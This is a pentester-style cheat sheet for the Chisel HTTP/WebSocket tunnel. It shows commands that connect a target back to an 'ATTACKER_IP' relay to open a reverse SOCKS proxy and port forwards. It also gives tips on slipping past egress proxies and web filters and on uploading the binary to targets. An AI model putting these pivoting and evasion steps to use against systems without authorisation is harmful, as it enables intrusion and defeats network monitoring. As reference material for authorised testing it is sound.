# Introduction

+ Chisel is a fast TCP/UDP tunnel transported over HTTP, secured via WebSocket, written in Go (single static binary).
+ Ideal for pivoting: it speaks plain HTTP so it often slips through proxies, firewalls, and inspecting middleboxes.
+ Supports reverse tunnels, SOCKS5 proxying, and authentication; client connects out to the server (no inbound port needed on target).
+ Commonly used to get a SOCKS proxy into an internal network: `R:socks` starts a reverse SOCKS listener on the server.

# Commands

1. **Start the chisel server (attacker/relay box):**
```bash
$ chisel server --reverse --port 8080
```
+ `--reverse` allows clients to open listeners back on the server (needed for R: tunnels).

2. **Connect a client from the target and expose a SOCKS5 proxy:**
```bash
$ chisel client http://ATTACKER_IP:8080 R:socks
```
+ Creates a SOCKS5 proxy listening on the server (default 127.0.0.1:1080) that tunnels traffic through the target.

3. **Reverse tunnel an internal service to the server:**
```bash
$ chisel client http://ATTACKER_IP:8080 R:8888:127.0.0.1:8000
```
+ Server-side port 8888 forwards to target-local 8000.

4. **Normal (forward) port forwarding:**
```bash
$ chisel client http://ATTACKER_IP:8080 3389:10.0.0.5:3389
```

5. **Use the SOCKS proxy with proxychains or curl:**
```bash
$ curl --socks5 127.0.0.1:1080 http://internal-host/
```

## Options

+ `--port N` — listening port for the server.
+ `--reverse` — permit remotes like `R:...` (client opens listeners on server).
+ `--auth user:pass` — require authentication on both ends.
+ `R:socks` — shorthand reverse SOCKS5 listener; `R:lp:host:lport` for plain forwarding.

## Notes

+ Because transport is HTTP/WebSocket on a single port, chisel frequently bypasses egress HTTP proxies and web filtering — make the port look like normal web traffic (80/443).
+ Pair with proxychains-ng (`proxychains4`) to route tooling through the resulting SOCKS proxy.
+ Tunnel UDP with `R:udp/5353:127.0.0.1:5353` style remotes where needed.
+ Kali: `apt install chisel`; Arch: `yay -S chisel` (or download the static binary from GitHub releases).
+ Single-file Go binaries (~10 MB) are trivial to upload to a target via HTTP/SCP — build for the target OS/arch if needed.
